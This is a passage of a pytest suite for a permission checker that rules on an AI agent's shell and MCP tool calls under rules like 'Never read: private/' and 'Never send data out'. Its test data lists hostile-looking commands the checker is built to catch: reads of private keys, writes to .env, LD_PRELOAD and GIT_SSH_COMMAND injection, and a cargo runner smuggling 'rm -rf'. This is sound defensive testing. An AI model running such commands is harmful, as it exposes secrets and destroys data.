        return original(path, *args, **kwargs)

    monkeypatch.setattr(protect_shell.os, "open", unreadable)
    assert check() == "ask"


def test_checker_output_and_redirects(project):
    _, call, activate, _ = project
    activate(CHANGE_ONLY)
    for command in (
        "ruff check . --output-file=.env",
        "eslint . -o release/report",
        "eslint --format --output-file=.env .",
        "mypy . --cache-dir release/",
        "tsc --noEmit --outDir=release .",
        "shellcheck . > .env",
        "git diff HEAD~1 > .env",
        "git diff @{u}~2 > .env",
    ):
        assert call("Bash", {"command": command})[0] == "deny", command


def test_exact_section_after_protect(tmp_path):
    source = tmp_path / "ARDUR.md"
    source.write_text(PROFILE + "## Block\n- Write files\n")
    profile = load_ardur_profile(source)
    assert "Never publish" in profile.protect
    assert "Write" in profile.forbidden_tools


@pytest.mark.parametrize("marker", ["directory", "file"])
def test_worktree_paths(project, marker):
    root, call, _, _ = project
    git = root.parent / ".git"
    if marker == "file":
        git.write_text("gitdir: elsewhere")
    else:
        git.mkdir()
    for command in (
        "git show HEAD:project/private/key",
        "git cat-file -p HEAD:project/private/key",
        "git -C src show HEAD:project/private/key",
        "git -C src show HEAD:../private/key",
        "git show HEAD:./private/key",
    ):
        assert call("Bash", {"command": command})[0] == "deny", command
    assert call("Bash", {"command": "git show HEAD:project/src/main"})[0] == "allow"


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_protected_shell_options(project, handler, shell):
    call = _matrix_call(
        project, ["Never read: secrets/", "Never read: private/", *CHANGE_ONLY]
    )
    for command in (
        "git log -L :main:secrets/app.py",
        "git log -L1,5:secrets/key",
        "git log -L 1,5:private/key",
        "git log -L:main:private/key",
        "git log --output=release/out",
        "git commit --file=private/key",
        "git add --pathspec-from-file=private/key",
        "file --files-from=private/key",
        "base64 --input=private/key",
        "sort --temporary-directory=release src/data",
        "sort -Trelease src/data",
        "cat private/key 2>/dev/null",
        "cat /dev/stdout",
        "cat /dev/null > /dev/stderr",
        "echo hi > /dev/null && cat /outside/file",
        "echo test > /dev/null/other",
        "echo test > /dev/stderr > .env",
        "cd private && cat key",
        "cd src && cd - && cat private/key",
        "rg TODO private/",
        "pytest -x --basetemp=release",
        "black -l 100 release/",
    ):
        assert call(shell, {"command": command}, handler)[0] == "deny", command
    for command in (
        "git show HEAD:project/private/key",
        "git log -L1,5:src/app.py",
        "git log -Gprivate/key",
        "file --unknown=private/key",
        "base64 --unknown=private/key",
        "sort --unknown=release",
        "go test -exec helper ./...",
        "go build -toolexec helper ./...",
        "go vet -vettool helper ./...",
        "find src -exec helper {} +",
        "rg TODO",
        "cd - && cat notes",
    ):
        status, reason = call(shell, {"command": command}, handler)
        if handler == handle_pre_tool_use:
            assert status == "ask", (command, reason)
        else:
            assert status == "deny" and "ask unavailable" in reason, (command, reason)


def test_standalone_cd(project, monkeypatch):
    root, call, _, _ = project
    monkeypatch.setenv("HOME", str(root.parent))
    for command in ("cd", "cd -"):
        assert call("Bash", {"command": command})[0] == "allow"
    assert call("Bash", {"command": "cd && cat file"})[0] == "deny"
    monkeypatch.setenv("HOME", str(root / "private"))
    assert call("Bash", {"command": "cd ~ && cat key"})[0] == "deny"


def test_prompt_for_file_command(project):
    _, call, activate, _ = project
    for mode in ({}, {"permission_mode": "acceptEdits"}):
        assert call("Bash", {"command": "cp src/app.py copy.py"}, **mode)[0] == "allow"
        assert call("Bash", {"command": "cp src/app.py .env"}, **mode)[0] == "deny"
    activate([*CHANGE_ONLY, "If unsure: block"])
    assert call("Bash", {"command": "cp --backup src/app.py copy.py"})[0] == "deny"


REMOTE_COMMANDS = [
    "pip install x",
    "python -m pip install x",
    "npm install pkg",
    "git fetch",
    "git pull",
]


@pytest.mark.parametrize(
    "rule", ["Never read: private/", "Never send data out", "Never publish"]
)
def test_remote_commands(project, rule):
    _, call, activate, _ = project
    activate([rule])
    for command in REMOTE_COMMANDS:
        status, reason = call("Bash", {"command": command})
        if rule == "Never publish":
            assert status == "allow", command
        else:
            assert status == "ask" and rule in reason and "remotes" in reason, command


def test_possible_deletion(project):
    _, call, activate, _ = project
    activate(["Never delete files"])
    for command in (
        "patch -p1 < x.patch",
        "git apply",
        "git reset --hard",
        "git stash pop",
        "git merge",
    ):
        status, reason = call("Bash", {"command": command})
        assert status == "ask" and "Never delete files" in reason, command


# Run real signed pre-call fixtures. The command strings are never executed.
DEVELOPER_COMMANDS = """
pytest
pytest -q
pytest -x
pytest -k name
pytest -q -x --lf
pytest -v tests/
pytest -q --disable-warnings
python -m pytest -x
python3 -m pytest -q tests/
pytest --maxfail=1
go test ./...
go test -run X ./...
go test -count=1 ./...
go test -v ./...
cargo test
cargo test -- --nocapture
cargo test --workspace
npm test
pnpm test
yarn test
jest
vitest
ruff check src/
ruff format --check src/
python -m ruff check src/
mypy --strict src/
black -l 100 src/
black --check src/
black --diff src/
eslint src/
flake8 src/
pyright src/
pylint src/
tsc --noEmit
shellcheck scripts/run.sh
prettier --check src/
gofmt -d src/main.go
go vet ./...
golangci-lint run ./...
cargo fmt -- --check
cargo clippy
cargo check
cargo build
cargo build --release
go build ./...
go build -o build/app ./cmd/app
git status
git status --short
git log -5
git log --oneline -10
git log --oneline | head -5
git branch
git remote -v
git tag -l
git diff -- src/
git diff --stat -- src/
git show HEAD:src/app.py
git blame src/app.py
git rev-parse HEAD
git add src/app.py
git switch -c feature
ls
ls -la
ls src/
pwd
cd
cd -
cd ~
cd src && ls
cd src && cd - && pwd
cat README.md
cat src/app.py
head -n 5 README.md
tail -n 3 README.md
less README.md
file README.md
stat src/app.py
wc -l README.md
du -sh src/
sort README.md
grep -n TODO src/app.py
grep -rn TODO src/
rg TODO src/
rg -n TODO src/
mkdir -p build/out
touch build/out
cat README.md | head
pytest -q 2>/dev/null
go test ./... > /dev/null
git status &>/dev/null
git status > /dev/stdout
echo "ok" > /dev/null
ls 2> /dev/stderr
ls >>/dev/null
echo ok && pytest -q
""".strip().splitlines()

BROAD_READS = [
    "git diff HEAD~1",
    "git diff --stat",
    "git show HEAD",
    "ruff check .",
    "eslint .",
    "mypy .",
    "mypy --strict .",
    "rg TODO",
]


@pytest.mark.parametrize("handler,shell", ADAPTERS)
@pytest.mark.parametrize("profile", ["change", "read", "all"])
def test_everyday_developer(project, monkeypatch, handler, shell, profile):
    root = project[0]
    (root / ".git").mkdir()
    for directory in ("build", "tests", "scripts"):
        (root / directory).mkdir()
    monkeypatch.setenv("HOME", str(root))
    monkeypatch.delenv("CDPATH", raising=False)
    read = ["Never read: private/"]
    lines = {
        "change": CHANGE_ONLY,
        "read": read,
        "all": [
            *CHANGE_ONLY,
            *read,
            "Never delete files",
            "Never send data out",
            "Never publish",
        ],
    }
    call = _matrix_call(project, lines[profile])
    assert len(set(DEVELOPER_COMMANDS)) >= 80
    for command in [*DEVELOPER_COMMANDS, *BROAD_READS, *REMOTE_COMMANDS]:
        status, reason = call(shell, {"command": command}, handler)
        review = (
            profile != "change" and command in BROAD_READS + REMOTE_COMMANDS
        ) or command == "git pull"
        if review and handler != handle_pre_tool_use:
            assert status == "deny" and "ask unavailable" in reason, (command, reason)
        else:
            assert status == ("ask" if review else "allow"), (command, reason)


ROUND_SIX = {
    "allow": [
        "go test -race",
        "go test -cover",
        "go test -count=1",
        "pytest -n auto",
        "pytest -x",
        "pytest --maxfail=2",
        "cargo test --all-features",
        "cargo test --release",
        "mypy --ignore-missing-imports",
        "npm test -- --coverage",
        "jest --runInBand",
        "jest --color=auto",
        "tsc --noEmit --pretty",
        "pytest -o log_file=src/report",
        "pytest -o testpaths=release",
        "pytest --custom src/data",
        "pytest --custom=src/data",
        "pytest -o cache_dir=src/cache",
        "pytest -o testpaths=src",
        "cargo test --config src/settings.toml",
        "cargo check --config=release/settings.toml",
        "cargo --config src/settings.toml test",
        "cat < /dev/null",
        "pytest </dev/null",
        "git show HEAD:README.md",
        "cd src && git show HEAD:README.md",
        "cd && ls",
        "cd src && cd && cat README.md",
        "base64 -isrc/data -osrc/out",
    ],
    "ask": [
        """cargo test --config 'target.x86_64-unknown-linux-gnu.runner="rm -rf release"'""",
        """cargo build --config='target.host.linker="helper"'""",
        """cargo --config 'build.rustc-wrapper="helper"' check""",
        "cargo test --config absent.toml",
        "cargo test --config src",
        "pytest -o addopts=-q",
        "pytest -o custom_key=word",
        "pytest -o cache_dir=",
        "pytest -p helper",
        "jest --runner helper",
        "npm test -- --script-shell=helper",
        "go test -toolexec=helper",
        "mypy --python-executable=helper",
        "cargo test --target-runner=helper",
        "jest --custom='rm -rf release'",
        "pytest --custom 'echo hello'",
        """pytest --custom='a"b'""",
        "pytest --custom='a|b'",
        "base64 -zsrc/file",
        "base64 -zunknown",
        "pytest -o 'addopts=-o addopts=-q'",
        "pytest -o junit_family=custom",
        "pytest -o unknown_key=release",
        "npm test -- --node-options=helper",
        "RUSTFLAGS+=helper cargo test",
        *[
            f"{name}=helper cargo test"
            for name in (
                "CARGO_TARGET_HOST_RUNNER",
                "CARGO_HOME",
                "RUSTC_WRAPPER",
                "RUSTFLAGS",
                "GIT_SSH_COMMAND",
                "GIT_EXTERNAL_DIFF",
                "PAGER",
                "EDITOR",
                "npm_config_script_shell",
                "PYTHONSTARTUP",
                "LD_PRELOAD",
                "DYLD_INSERT_LIBRARIES",
            )
        ],
        "NODE_OPTIONS='--require helper' npm test",
    ],
    "deny": [
        "cargo test --config private/key",
        "cargo --config=private/key test",
        "GIT_EXTERNAL_DIFF=helper cat private/key",
        "pytest -o cache_dir=release",
        "pytest --override-ini=cache_dir=release",
        "pytest -ocache_dir=release",
        "python -m pytest -o log_file=release/log",
        "pytest -o junit_xml=release/test.xml",
        "pytest -o junitxml=release/test.xml",
        "pytest -o basetemp=release",
        "pytest --override-ini rootdir=private",
        "pytest -o 'testpaths=src private'",
        "pytest -o 'addopts=--log-file=release/log'",
        "pytest -o 'addopts=-o cache_dir=release'",
        "pytest --custom=private/key",
        "pytest --custom=release",
        "pytest --custom release",
        "pytest --custom=.env",
        "jest --custom=~/private/key",
        "pytest --custom src --basetemp=release",
        "cat < /dev/stdout",
        "cat < /dev/null > .env",
        "cat < /dev/null && cat /outside/file",
        "cd src && cd && cat private/key",
        "git show HEAD:private/key",
        "base64 -iprivate/key",
        "base64 -orelease/x",
        "base64 -o.env",
        "base64 -o=release/x",
        "base64 -zprivate/key",
        "base64 -zrelease",
    ],
}


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_runner_and_path_decisions(project, monkeypatch, handler, shell):
    root = project[0]
    call = _matrix_call(
        project,
        [
            *CHANGE_ONLY,
            "Never read: private/",
            "Never delete files",
            "Never send data out",
            "Never publish",
        ],
    )
    (root / ".git").mkdir()
    (root / "README.md").touch()
    for folder in ("src", "release"):
        (root / folder / "settings.toml").touch()
    monkeypatch.setenv("HOME", str(root))
    monkeypatch.delenv("CDPATH", raising=False)
    for expected, commands in ROUND_SIX.items():
        for command in commands:
            status, reason = call(shell, {"command": command}, handler)
            if expected == "ask" and handler != handle_pre_tool_use:
                assert status == "deny" and "ask unavailable" in reason, (
                    command,
                    reason,
                )
            else:
                assert status == expected, (command, status, reason)


def test_home_and_host_cwd(project, monkeypatch):
    root, call, _, _ = project
    monkeypatch.setenv("HOME", str(root.parent))
    monkeypatch.delenv("CDPATH", raising=False)
    for command in ("cd && ls", "cd src && cd && pwd", "cd && echo ok"):
        assert call("Bash", {"command": command})[0] == "allow"
    for command in ("cd && cat file", "cd && ls private", "cd && pytest"):
        assert call("Bash", {"command": command})[0] == "deny"
    assert call("Bash", {"command": "cd release"})[0] == "allow"
    assert call("Bash", {"command": "touch x"}, cwd=root / "release")[0] == "deny"
    assert call("Bash", {"command": "touch x"}, cwd=root)[0] == "allow"
    (root.parent / ".git").mkdir()
    assert call("Bash", {"command": "git show HEAD:README.md"})[0] == "deny"


ROUND_SEVEN = {
    "allow": [
        'pytest -k "a and b"',
        'pytest -m "not slow"',
        "go test -run 'A|B'",
        "go test -run '^TestX$'",
        "go test -race -run='^A|B$' ./...",
        "go build -ldflags=-s",
        'jest -t "renders title"',
        "cargo test -- --skip slow",
        'cargo test -- --skip "slow test"',
        "cut -d. -f1",
        "sort -t. -k2",
        r"tr -d '\r'",
        "paste -d,",
        "tsc --module esnext",
        "tsc --target es2022",
        "tsc --moduleResolution bundler",
        "pytest --ignore=release",
        "pytest --ignore=private",
        "pytest --deselect=private/test.py::test_one",
        "jest --testPathIgnorePatterns=release",
        "ruff check --exclude release",
        "diff file /dev/null",
        "cmp a /dev/null",
    ],
    "ask": [
        "go test -extld helper",
        "go build -ldflags=-extld=helper",
        "go test -ldflags '-extld=helper'",
        "pytest --pythonpath helper",
        "eslint --parser=helper",
        "prettier --parser helper",
        "jest --resolver helper",
        "pytest --module helper",
        "pytest --custom 'a and b'",
        "pytest -k 'a; b'",
        "pytest -m 'a & b'",
        "jest -t 'a > b'",
        "go test -run '$NAME'",
        "go test -run 'A|B;C'",
        "go test -run '\x60helper\x60'",
        "go test -run A|helper",
        "go test -run 'A|B' | head",
        "pytest -k 'a and b' > result",
        "pytest -m 'not slow' ; pwd",
        "cargo build -- --skip 'slow test'",
    ],
    "deny": [
        "pytest -k 'a and b' > .env",
        "go test -run 'A|B' && cat private/key",
        "go test -run '^TestX$' -o release/bin",
        "jest -t 'renders title' --outputFile=release/log",
        "cargo test -- --skip slow > release/report",
        "cut -d. -f1 private/key",
        "sort -t. -k2 -o.env",
        "paste -d, private/key",
        r"tr -d '\r' < private/key",
        "tsc --module esnext --outDir release",
        "pytest --ignore=release --basetemp=release",
        "pytest --ignore=private private/key",
        "ruff check --exclude release --output-file release/log",
        "diff private/key /dev/null",
        "cmp /outside/a /dev/null",
        "cmp a /dev/null/other",
        "diff file /dev/null > .env",
    ],
}


def _expect_command(call, handler, shell, command, expected):
    status, reason = call(shell, {"command": command}, handler)
    if expected == "ask" and handler != handle_pre_tool_use:
        assert status == "deny" and "ask unavailable" in reason, (
            command,
            status,
            reason,
        )
    else:
        assert status == expected, (command, status, reason)


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_developer_options(project, handler, shell):
    call = _matrix_call(
        project,
        [
            *CHANGE_ONLY,
            "Never read: private/",
            "Never delete files",
            "Never send data out",
            "Never publish",
        ],
    )
    for expected, commands in ROUND_SEVEN.items():
        for command in commands:
            _expect_command(call, handler, shell, command, expected)


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_install_targets(project, monkeypatch, handler, shell):
    root, call, activate, _ = project
    monkeypatch.setenv("VIRTUAL_ENV", str(root / "env"))
    for command, paths, expected in [
        ("npm install lodash", "package.json, package-lock.json", "deny"),
        ("npm install lodash", "package.json", "deny"),
        ("npm install lodash", "package-lock.json", "deny"),
        ("npm install", "package-lock.json", "ask"),
        ("npm install --no-save lodash", "package.json", "ask"),
        ("cd src && npm install lodash", "package.json", "ask"),
        ("npm ci", "node_modules/", "deny"),
        ("npm ci", "package-lock.json", "allow"),
        ("npm install", "node_modules/lib/file", "ask"),
        ("pnpm install", "pnpm-lock.yaml", "ask"),
        ("pnpm install", "package.json", "ask"),
        ("pnpm install", "node_modules/", "deny"),
        ("yarn install", "yarn.lock", "ask"),
        ("yarn install", "package.json", "ask"),
        ("yarn install", "node_modules/", "deny"),
        ("pip install pkg", "env/", "deny"),
        ("python -m pip install pkg", "env/lib/", "ask"),
        ("pip3 install -r requirements.txt", "requirements.txt", "allow"),
        ("pip install --report requirements.txt pkg", "requirements.txt", "deny"),
        ("pip install --output=requirements.txt pkg", "requirements.txt", "deny"),
        ("uv pip install pkg", "env/", "deny"),
        ("uv pip sync requirements.txt", "requirements.txt", "allow"),
        ("poetry install", "pyproject.toml", "ask"),
        ("poetry install", "poetry.lock", "ask"),
        ("poetry sync", "poetry.lock", "ask"),
        ("uv sync", "uv.lock", "ask"),
        ("uv sync", "pyproject.toml", "ask"),
        ("uv sync", ".venv/", "deny"),
        ("cargo fetch", "Cargo.toml", "ask"),
        ("cargo fetch", "Cargo.lock", "ask"),
        ("cargo fetch", "target/", "ask"),
        ("cargo install tool", "target/", "ask"),
        ("go mod download", "go.mod", "ask"),
        ("go mod download", "go.sum", "ask"),
        ("go install example", "go.mod", "ask"),
        ("npm install lodash", "release/", "allow"),
    ]:
        activate(compile_rules([f"Never change: {paths}"], root))
        _expect_command(call, handler, shell, command, expected)
    monkeypatch.setenv("VIRTUAL_ENV", str(root.parent / "external"))
    activate(CHANGE_ONLY)
    _expect_command(call, handler, shell, "pip install pkg", "allow")
    for line in ("Never read: private/", "Never send data out"):
        activate([line])
        _expect_command(call, handler, shell, "npm install lodash", "ask")


FILTER_OUTPUTS = {
    "allow": [
        "uniq docs/a.md",
        "uniq -",
        "uniq -c .env",
        "uniq -f 1 .env",
        "uniq -- - docs/out",
        "xxd .env",
        "xxd -r -",
        "xxd -o 16 .env",
        "sort docs/a.md",
        "sort .env",
        "sort -o docs/out .env",
        "base64 -i .env",
        "base64 -i .env -o docs/out",
        "cmp docs/a.md .env",
        "diff docs/a.md .env",
        "paste docs/a.md .env",
        r"tr -d '\r'",
    ],
    "deny": [
        "echo replaced | uniq - .env",
        "uniq -- - .env",
        "uniq -c - .env",
        "uniq -f 1 - .env",
        "uniq /dev/stdin .env",
        "uniq docs/a.md .env",
        "uniq private/key docs/out",
        "xxd -r - .env",
        "xxd -r /dev/stdin .env",
        "xxd -r -p - .env",
        "xxd -r -s 12 - .env",
        "xxd - .env",
        "xxd docs/a.md .env",
        "xxd private/key docs/out",
        "iconv -o .env docs/a.md",
        "iconv -o.env docs/a.md",
        "iconv --output=.env docs/a.md",
        "cmp docs/a.md private/key",
        "diff docs/a.md private/key",
        "comm docs/a.md private/key",
        "join -o 1.1 docs/a.md private/key",
        "comm docs/a.md .env > .env",
        "join docs/a.md .env > .env",
        "paste docs/a.md .env > .env",
        "tr a b > .env",
        "base64 -o .env",
        "base64 -Do .env",
        "base64 -Do.env",
        "base64 --output=.env",
        "sed -i 's/x/y/' .env",
        "sed -n 'w .env' docs/a.md",
        "sed 's/x/y/w .env' docs/a.md",
        """awk '{print > ".env"}' docs/a.md""",
        """awk '{print >> ".env"}' docs/a.md""",
        "sort -o .env docs/a.md",
        "sort -uo.env docs/a.md",
        "sort --out .env docs/a.md",
        "sort --output=.env docs/a.md",
        "sort -uTrelease docs/a.md",
        "less -O.env docs/a.md",
        "less --log-file=.env docs/a.md",
        "split - release/part",
        "split docs/a.md release/part",
        "csplit -f release/x docs/a.md 2",
        "csplit --prefix=release/x docs/a.md 2",
        "dd if=docs/a.md of=.env",
        "gzip .env",
        "gunzip .env.gz",
        "bzip2 .env",
        "bzip2 -d .env.bz2",
        "xz .env",
        "xz -d .env.xz",
        "gzip -c private/key",
        "tar -cf .env docs/a.md",
        "tar cf .env docs/a.md",
        "tar --create --file=.env docs/a.md",
        "tar -xf docs/a.tar -C release",
        "tar -xf docs/a.tar .env",
        "tar -tf private/key",
        "unzip private/key",
        "unzip docs/a.zip -d release",
        "unzip docs/a.zip -drelease",
        "cp - .env",
        "mv docs/a.md .env",
        "ln -s docs/a.md .env",
        "install docs/a.md .env",
        "tee - .env",
    ],
    "ask": [
        "uniq --unknown docs/a.md",
        "xxd -unknown docs/a.md",
        "iconv -f utf8 .env",
        "comm docs/a.md .env",
        "join -o 1.1 docs/a.md .env",
        "tr a b",
        "sed -f docs/filter docs/a.md",
        "awk '{print > name}' docs/a.md",
        "split - docs/prefix",
        "csplit docs/a.md 2",
        "dd if=.env of=docs/out",
        "gzip -c .env",
        "gunzip -c .env",
        "bzip2 -c .env",
        "xz -c .env",
        "gzip -k .env",
        "tar -xf docs/a.tar",
        "tar -tf .env",
        "unzip docs/a.zip",
        "less +command docs/a.md",
        "file -vC",
    ],
}


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_filter_outputs(project, handler, shell):
    call = _matrix_call(project, [*CHANGE_ONLY, "Never read: private/"])
    for expected, commands in FILTER_OUTPUTS.items():
        for command in commands:
            _expect_command(call, handler, shell, command, expected)


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_compression_deletes_input(project, handler, shell):
    _, call, activate, _ = project
    activate(["Never delete files"])
    for cmd in ("gzip", "gunzip", "bzip2", "xz"):
        _expect_command(call, handler, shell, f"{cmd} docs/data", "deny")
        _expect_command(call, handler, shell, f"{cmd} -c docs/data", "ask")


@pytest.mark.parametrize("tool", ["apply-patch", "APPLY_PATCH", "apply_patch"])
def test_patch_alias_workdir(project, tool):
    _, call, _, _ = project
    args = {"command": "*** Begin Patch\n*** Add File: out\n+ok\n*** End Patch"}
    assert call(tool, args, handle_host_event, workdir="release")[0] == "deny"
    assert call(tool, args, handle_host_event, workdir="src")[0] == "allow"
    assert (
        call(tool, dict(args, workdir="src"), handle_host_event, workdir="release")[0]
        == "deny"
    )


@pytest.mark.parametrize("name", ["café.txt", "cafe\u0301.txt", "cafß.txt"])
def test_unicode_single_wildcard(project, name):
    root, call, activate, _ = project
    (root / name).touch()
    activate(["Never read: caf?.txt"])
    assert call("Read", {"file_path": name})[0] == "deny"
    assert call("Read", {"file_path": "cafe2.txt"})[0] == "allow"


@pytest.mark.parametrize("cmd", ["head", "tail"])
@pytest.mark.parametrize(
    "option",
    ["-n 5", "-c 5", "--lines 5", "--bytes 5", "-n5", "-c5", "--lines=5", "--bytes=5"],
)
def test_count_operand(project, cmd, option):
    _, call, activate, _ = project
    activate(["Never read: 5"])
    assert call("Bash", {"command": f"{cmd} {option} README.md"})[0] == "allow"
    assert call("Bash", {"command": f"{cmd} {option} 5"})[0] == "deny"
    assert call("Bash", {"command": f"{cmd} -- 5"})[0] == "deny"


@pytest.mark.parametrize(
    "command,expected",
    [
        ("git branch push", "allow"),
        ("git branch clean", "allow"),
        ("git -C . branch push", "allow"),
        ("git -C . push", "deny"),
        ("git clean -fd", "deny"),
        ("git push", "deny"),
        ("git -C . -c color.ui=false --work-tree . push", "deny"),
        ("git -c a.b=c --no-pager push", "deny"),
        ("git --git-dir .git --work-tree=. clean", "deny"),
        ("git --namespace=project rm file", "deny"),
    ],
)
def test_git_global_options(project, command, expected):
    _, call, activate, _ = project
    activate(["Never publish", "Never delete files"])
    assert call("Bash", {"command": command})[0] == expected


def _everyday_inputs():
    # Exercise five simultaneous rules on ordinary work and explicit controls.
    for folder in ("src", "docs", "lib", "tests", "web", "assets"):
        for command in (
            "cp {0}/a {0}/b",
            "cp -r {0} out/",
            "install -m 644 {0}/a out/{0}",
            "ln -s {0}/a {0}-link",
            "mv {0}/a {0}/b",
        ):
            yield "copy", command.format(folder)
        for predicate in (
            "-name '*.tmp' -print",
            "-type f",
            "-maxdepth 2 -type d",
            "-size +4k",
            "-newer README",
            "-iname '*.md' -print0",
        ):
            yield "find", f"find {folder} {predicate}"
        for reader in (
            "sed -n '1,3p'",
            "sed 's/a/b/'",
            "sed -n '/todo/p'",
            "awk '{print $1}'",
            "awk '{print $1, $3}'",
            "awk '{print}'",
        ):
            yield "filter", f"{reader} {folder}/a"
        for formatter, pattern in (
            ("prettier --write", "**/*.ts"),
            ("prettier --check", "*.js"),
            ("black", "*.py"),
            ("ruff format", "**/*.py"),
            ("eslint --fix", "**/*.js"),
        ):
            yield "glob", f'{formatter} "{folder}/{pattern}"'
        for command in ("cat", "touch", "cp README", "head"):
            yield "missing", f"{command} {folder}/absent/../note"
    for manager in ("npm", "yarn", "pnpm"):
        for script in ("test", "lint", "typecheck"):
            for suffix in ("", " -- src"):
                yield "script", f"{manager} run {script}{suffix}"
            if manager != "npm":
                yield "script", f"{manager} {script}"
    yield "filter", """awk 'BEGIN{print "x"}'"""
    for group, command in (
        ("copy", "cp README release/file"),
        ("find", "find . -type f"),
        ("find", "find src -delete"),
        ("filter", "sed -n '1p' private/key"),
        ("script", "npm run deploy"),
        ("script", "npm publish"),
        ("script", "npm run test -- https://example.invalid"),
        ("glob", 'prettier --write "release/*.ts"'),
        ("missing", "cat absent/../private/key"),
    ):
        yield group, command


def _everyday_calls(shell):
    for group, command in _everyday_inputs():
        yield group, shell, {"command": command}
    for verb in ("read", "write"):
        for folder in (
            "src",
            "docs",
            "lib",
            "tests",
            "web",
            "assets",
            "private",
            "release",
        ):
            yield "mcp", f"mcp__files__{verb}", {"items": [{"path": f"{folder}/a"}]}


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_everyday_protect(project, handler, shell):
    lines = [
        "Never read: private/",
        "Never change: release/",
        "Never delete files",
        "Never send data out",
        "Never publish",
    ]
    call = _matrix_call(
        project, lines, tools=[shell, "mcp__files__read", "mcp__files__write"]
    )
    for group, name, args in _everyday_calls(shell):
        status, reason = call(name, args, handler)
        command = args.get("command", "")
        if group == "mcp":
            folder = args["items"][0]["path"].split("/")[0]
            blocked = folder == "private" or (
                folder == "release" and name.endswith("write")
            )
        else:
            blocked = any(
                word in command
                for word in ("private/", "release/", "-delete", "publish", "https:")
            )
        if command.startswith(("mv ", "find . ", "npm run deploy")):
            assert status == "ask" or (status == "deny" and "ask unavailable" in reason)
        else:
            assert status == ("deny" if blocked else "allow"), (args, status, reason)


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_visible_targets_and_uncertainty(project, handler, shell):
    root = project[0]
    (root / "src/link").symlink_to("../release")
    (root / "src/hidden").symlink_to("../private")
    (root / "broken").symlink_to("absent")
    (root / "loop").symlink_to("loop")
    call = _matrix_call(project, ["Never change: release/", "Never read: private/"])
    for command in (
        "mv a b",
        "cp -r docs out/",
        "ln -s target link",
        "install -m 644 a b",
        "sed 's/hello/world/g' README",
        "find docs lib -newer stamp -type f",
        'prettier --write "docs/file?.ts"',
        'prettier --write "docs/file[0-9].ts"',
        "cp -r docs absent/../out",
    ):
        _expect_command(call, handler, shell, command, "allow")
    for command in (
        "mv release/file b",
        "mv a release/file",
        "ln -s ../private/key src/new",
        "install -m 644 a release/file",
        "cp a missing/../release/file",
        "find docs -newer private/key",
        "find docs private -print",
        "sed 's/a/b/' README private/key",
        "awk '{print $1}' private/key",
        "npm run lint -- release/file",
        "head missing/../loop",
        "touch missing/../broken",
        "touch missing/../src/link/file",
    ):
        _expect_command(call, handler, shell, command, "deny")
    for command in (
        "find src -print",
        "find docs -name *.tmp",
        "find docs -exec helper x +",
        "find docs -execdir helper x +",
        "find docs -ok helper x +",
        "find docs -fprint report",
        "find docs -fls report",
        "find docs -delete",
        "sed -i 's/a/b/' file",
        "sed -n 'w copy' file",
        "sed 's/a/b/e' file",
        """awk '{system("echo")}' file""",
        """awk '{print | "helper"}' file""",
        """awk '{"helper" | getline}' file""",
        """awk '{close("file")}' file""",
        'prettier --write "src/**/*.ts"',
        'prettier --write "**/*.ts"',
        "cp -r src out/",
        "cp --backup a b",
    ):
        status, _ = call(shell, {"command": command}, handler)
        assert status in {"deny", "ask"}, command


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_exact_mcp_grants(project, handler, shell):
    root, call, activate, _ = project
    (root / "alias").symlink_to("private")
    read = "mcp__files__read_file"
    write = "mcp__files__update"
    lines = ["Never read: private/", "Never change: .env"]
    activate(lines, tools=[read, write])
    for tool in (read, write):
        for path in (
            "private/f",
            "alias/f",
            "unknown/../private/f",
            "--file=private/f",
        ):
            args = {"first": "safe", "batch": ["ok", {"other": path}]}
            assert call(tool, args, handler)[0] == "deny"
    assert call(read, {"file": ".env"}, handler)[0] == "allow"
    assert call(write, {"file": ".env"}, handler)[0] == "deny"
    activate(lines, tools=["*"])
    assert call(read, {"file": "a"}, handler)[0] in {"ask", "deny", "unknown"}


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_forwarded_writes(project, handler, shell):
    call = _matrix_call(project, ["Never change: release/"])
    for command in (
        "npm run lint --",
        "yarn lint",
        "pnpm lint",
        "npm test --",
        "pnpm run typecheck",
    ):
        for flag in ("--fix", "--fix-only", "--write", "-w", "--fix-dry-run=false"):
            _expect_command(call, handler, shell, f"{command} {flag}", "ask")
            _expect_command(
                call, handler, shell, f"{command} {flag} release/app.py", "deny"
            )
        _expect_command(call, handler, shell, f"{command} --fix-dry-run", "allow")


@pytest.mark.parametrize("handler,shell", ADAPTERS)
@pytest.mark.parametrize("block", [False, True])
def test_forwarded_boolean_writes(project, handler, shell, block):
    lines = ["Never change: release/"]
    if block:
        lines.append("If unsure: block")
    call = _matrix_call(project, lines)
    review = "deny" if block else "ask"
    for flag in ("--fix", "--fix-only", "--write", "-w", "--fix-dry-run"):
        for value in ("true", "1", "yes", "ON", "false", "0", "no", "off"):
            write = value in {"true", "1", "yes", "ON"}
            if flag == "--fix-dry-run":
                write = not write
            command = f"npm run lint -- {flag}={value}"
            _expect_command(call, handler, shell, command, review if write else "allow")
    _expect_command(call, handler, shell, "yarn lint --fix=true release/a", "deny")
    _expect_command(call, handler, shell, "pnpm run typecheck --dry-run", "allow")


@pytest.mark.parametrize("handler,shell", ADAPTERS)
def test_mcp_resources_and_verbs(project, handler, shell):
    reads = ["read", "get_file", "list_directory", "search_files", "fetch_local_data"]
    others = [
        "read_write_file",
        "readFileWrite",
        "get_and_delete",
        "fetch_remote",
        "update",
    ]
    tools = ["mcp__local__" + verb for verb in reads + others]
    lines = ["Never change: release/", "Never read: private/"]
    call = _matrix_call(project, lines, tools=tools)
    for tool in tools:
        assert call(tool, {"files": {"private/a": "value"}}, handler)[0] == "deny"
        assert call(tool, {"files": {"private": "value"}}, handler)[0] == "deny"
        assert call(tool, {"files": {"../outside": "value"}}, handler)[0] == "deny"
        expected = "allow" if tool.removeprefix("mcp__local__") in reads else "deny"
        assert call(tool, {"files": {"release/app.py": "text"}}, handler)[0] == expected
    for text in (
        "hello " * 2000,
        "two\nlines",
        r"example\text",
        "  hello  ",
    ):
        assert call(tools[-1], {"path": text}, handler)[0] == "allow"
